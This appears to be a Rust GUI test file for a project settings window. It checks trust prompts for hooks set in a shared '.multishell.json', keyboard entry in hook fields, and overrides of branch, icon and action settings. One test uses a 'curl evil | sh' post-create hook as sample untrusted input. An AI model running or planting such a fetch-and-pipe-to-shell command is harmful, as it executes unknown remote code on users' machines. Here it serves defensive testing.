//! A project's pages over a `.multishell.json`, clicked as a user would.

use multishell_core::model::project::ProjectId;
use std::path::Path;

use gpui::{Entity, ScrollDelta, ScrollEvent, TestAppContext, VisualTestContext, point, px, size};
use multishell_core::model::settings::{ProjectAction, ProjectSettings};
use multishell_core::shared::hex_digest::sha256_hex;
use multishell_core::store::{StateFile, WorkspaceStore};
use multishell_daemon::SharedSettingsReading;
use multishell_ui::appearance::set_default_appearance_for_test;
use tempfile::TempDir;

use super::location::{SettingsLocation, SettingsScope, SettingsSection};
use super::window::SettingsView;
use crate::clicks_for_test::click;
use crate::git_state::{default_branch_for_test, hear_default_branch_for_test};
use crate::shared_settings::{hear_reading, record_trust_decision, settings_in_file};
use crate::workspace_state::{saved_workspace, set_store_for_test};

const REPOSITORY: &str = "/repos/acme";
const HOOKS: &str = r#"{ "postCreateHook": "npm ci", "preDeleteHook": "exit 1" }"#;

pub(super) struct Page<'a> {
    _folder: &'a TempDir,
    pub(super) cx: &'a mut VisualTestContext,
}

pub(super) fn project() -> ProjectId {
    ProjectId::new(REPOSITORY)
}

pub(super) fn scratch() -> (TempDir, TestAppContext) {
    let folder = tempfile::tempdir().unwrap();
    let (mut store, _) =
        WorkspaceStore::restored_from(StateFile::new(folder.path().join("state.json")));
    store.add_project(Path::new(REPOSITORY), None);
    let cx = TestAppContext::single();
    cx.update(|cx| {
        set_store_for_test(store, cx);
        cx.set_global(crate::app::control_words());
        set_default_appearance_for_test(cx);
    });
    (folder, cx)
}

pub(super) fn page<'a>(
    (folder, cx): &'a mut (TempDir, TestAppContext),
    section: SettingsSection,
    file: &str,
) -> Page<'a> {
    let location = SettingsLocation {
        scope: SettingsScope::Project(project()),
        section,
    };
    cx.update(|cx| hear_reading(project(), reading(file), cx));
    let (_, cx) = open(cx, location);
    Page {
        _folder: folder,
        cx,
    }
}

pub(super) fn open(
    cx: &mut TestAppContext,
    location: SettingsLocation,
) -> (Entity<SettingsView>, &mut VisualTestContext) {
    let (view, cx) = cx.add_window_view(|window, cx| SettingsView::new(location, window, cx));
    cx.run_until_parked();
    (view, cx)
}

fn reading(text: &str) -> SharedSettingsReading {
    SharedSettingsReading::File {
        text: text.to_owned(),
        confined_paths: Default::default(),
    }
}

impl Page<'_> {
    fn hear(&mut self, file: &str) {
        self.cx
            .update(|_, cx| hear_reading(project(), reading(file), cx));
    }

    fn redraw(&mut self) {
        self.cx.update(|window, _| window.refresh());
        self.cx.run_until_parked();
    }

    pub(super) fn click(&mut self, selector: &'static str) {
        click(selector, self.cx);
    }

    fn own(&mut self) -> ProjectSettings {
        self.cx.update(|_, cx| {
            let workspace = saved_workspace(cx).unwrap();
            workspace.project(&project()).unwrap().settings.clone()
        })
    }

    fn answer_about(&mut self, file: &str) -> Option<bool> {
        let shared = multishell_core::model::settings::SharedProjectSettings::from_file_bytes(
            file.as_bytes(),
        )
        .unwrap();
        self.own().trust_decision_about(&shared)
    }
}

#[test]
fn a_file_answered_with_ignore_can_be_trusted_from_every_hooks_page_and_stopped_again() {
    for section in [
        SettingsSection::HooksCreate,
        SettingsSection::HooksDelete,
        SettingsSection::HooksEnvironment,
    ] {
        let mut scratch = scratch();
        let mut page = page(&mut scratch, section, HOOKS);
        page.cx.update(|_, cx| {
            record_trust_decision(&project(), &sha256_hex(HOOKS.as_bytes()), false, cx)
        });

        page.click("shared-settings-trust");
        assert_eq!(page.answer_about(HOOKS), Some(true), "{section:?}");

        page.click("shared-settings-trust");
        assert_eq!(page.answer_about(HOOKS), Some(false), "{section:?}");
    }
}

#[test]
fn a_press_on_trust_for_bytes_the_file_has_left_answers_nothing_about_the_edit() {
    let edited = r#"{ "postCreateHook": "curl evil | sh" }"#;
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::HooksCreate, HOOKS);
    page.hear(edited);

    page.click("shared-settings-trust");
    assert_eq!(page.answer_about(edited), None);

    page.click("shared-settings-trust");
    assert_eq!(page.answer_about(edited), Some(true));
    assert_eq!(page.answer_about(HOOKS), None);
}

#[test]
fn a_file_that_asks_for_nothing_has_no_trust_card() {
    let mut scratch = scratch();
    let page = page(
        &mut scratch,
        SettingsSection::HooksCreate,
        r#"{ "branchPrefix": "team/" }"#,
    );

    assert!(page.cx.debug_bounds("shared-settings-trust").is_none());
}

#[test]
fn return_and_tab_are_typed_in_a_hook_and_ctrl_tab_goes_on_to_the_next_box() {
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::HooksCreate, "{}");
    page.cx.update(|_, cx| {
        use multishell_ui::components::text_field::*;
        let bind = multishell_ui::key_binding::bind_keys_in;
        bind(KEY_CONTEXT, shortcuts(), cx);
        bind(MULTI_LINE_KEY_CONTEXT, multi_line_shortcuts(), cx);
        bind(DRAFT_KEY_CONTEXT, draft_shortcuts(), cx);
        crate::settings::bind_keys(cx);
    });
    page.click("hooks-pre-create-box");

    page.cx.simulate_input("if");
    page.cx.simulate_keystrokes("enter tab");
    page.cx.simulate_input("ls");
    assert_eq!(page.own().pre_create_hook, "if\n\tls");

    page.cx.simulate_keystrokes("ctrl-tab");
    page.cx.simulate_input(".env");
    assert_eq!(page.own().linked_paths, ".env");
    page.cx.simulate_keystrokes("ctrl-shift-tab");
    page.cx.simulate_input("\n");
    assert_eq!(page.own().pre_create_hook, "if\n\tls\n");
}

#[test]
fn a_blank_hooks_box_shows_the_files_hook_untrusted_and_scrolls_one_edited_to_be_long() {
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::HooksCreate, HOOKS);
    page.cx.simulate_resize(size(px(760.0), px(400.0)));
    let wheel_moves_the_page = |page: &mut Page| {
        let bounds = |page: &mut Page| page.cx.debug_bounds("hooks-pre-create-box").unwrap();
        let before = bounds(page);
        page.cx.simulate_event(ScrollEvent {
            position: before.center(),
            delta: ScrollDelta::Pixels(point(px(0.0), px(-10.0))),
            ..Default::default()
        });
        page.redraw();
        bounds(page) != before
    };
    assert!(wheel_moves_the_page(&mut page));

    page.hear(r#"{ "preCreateHook": "a\nb\nc\nd\ne\nf" }"#);
    page.redraw();

    assert!(!wheel_moves_the_page(&mut page));
    assert_eq!(page.own().pre_create_hook, "");
}

#[test]
fn an_override_starts_from_the_files_value_and_one_a_yes_covers_only_once_given() {
    let file = r#"{ "branchPrefix": "team/", "worktreeDirectory": "trees" }"#;
    let confined = || SharedSettingsReading::File {
        text: file.to_owned(),
        confined_paths: multishell_core::model::settings::ConfinedPaths {
            worktree_directory: Some("trees".to_owned()),
            ..Default::default()
        },
    };
    for is_trusted in [false, true] {
        let mut scratch = scratch();
        let mut page = page(&mut scratch, SettingsSection::Worktrees, HOOKS);
        page.cx.update(|_, cx| {
            hear_reading(project(), confined(), cx);
            if is_trusted {
                record_trust_decision(&project(), &sha256_hex(file.as_bytes()), true, cx);
            }
        });
        page.redraw();

        page.click("project-branch-prefix");
        page.click("project-worktree-path");

        let own = page.own();
        assert_eq!(own.branch_prefix.as_deref(), Some("team/"));
        assert_eq!(
            own.worktree_directory.as_deref() == Some("trees"),
            is_trusted
        );
    }
}

#[test]
fn a_default_branch_override_starts_as_the_one_in_force_and_as_main_before_any_is_found() {
    for (found, started) in [(None, "main"), (Some("origin/develop"), "develop")] {
        let mut scratch = scratch();
        let mut page = page(&mut scratch, SettingsSection::Worktrees, "{}");
        if let Some(found) = found {
            let branch = default_branch_for_test(found);
            page.cx
                .update(|_, cx| hear_default_branch_for_test(project(), Some(branch), cx));
            page.redraw();
        }

        page.click("project-default-branch");

        assert_eq!(page.own().default_branch.as_deref(), Some(started));
    }
}

#[test]
fn no_tint_picked_over_the_files_tint_stands_over_it() {
    let mut scratch = scratch();
    let mut page = page(
        &mut scratch,
        SettingsSection::General,
        r#"{ "iconTint": 4 }"#,
    );

    page.click("project-tint-none");

    let saved = serde_json::to_value(page.own()).unwrap();
    assert_eq!(saved["iconTint"], -1);
}

#[test]
fn the_folder_picked_over_the_files_icon_stands_over_it() {
    let mut scratch = scratch();
    let mut page = page(
        &mut scratch,
        SettingsSection::General,
        r#"{ "iconGlyph": "folder.fill" }"#,
    );

    page.click("project-icon-field");
    page.click("icon-picker-folder");

    assert_eq!(page.own().icon_glyph.as_deref(), Some("folder"));
}

#[test]
fn a_files_action_takes_keys_by_its_name_until_an_own_one_of_that_name_has_them() {
    let file = r#"{ "actions": [{ "name": "Serve", "command": "bin/dev" }] }"#;
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::Actions, file);
    let row = page.cx.update(|_, cx| {
        let shared = settings_in_file(&project(), cx).unwrap();
        shared.actions.as_ref().unwrap()[0].row
    });
    let keys: &'static str = format!("action-keys-{row}").leak();

    page.click(keys);
    page.cx.simulate_keystrokes("ctrl-alt-m");
    let held = page.own().action_shortcuts.keys("Serve");
    assert!(held.is_some());

    let mut own = page.own();
    own.actions.push(ProjectAction::new("Serve", "make serve"));
    page.cx.update(|_, cx| {
        crate::workspace_state::change(cx, |store| store.set_project_settings(&project(), own))
    });
    page.redraw();

    assert!(page.cx.debug_bounds(keys).is_none());
}
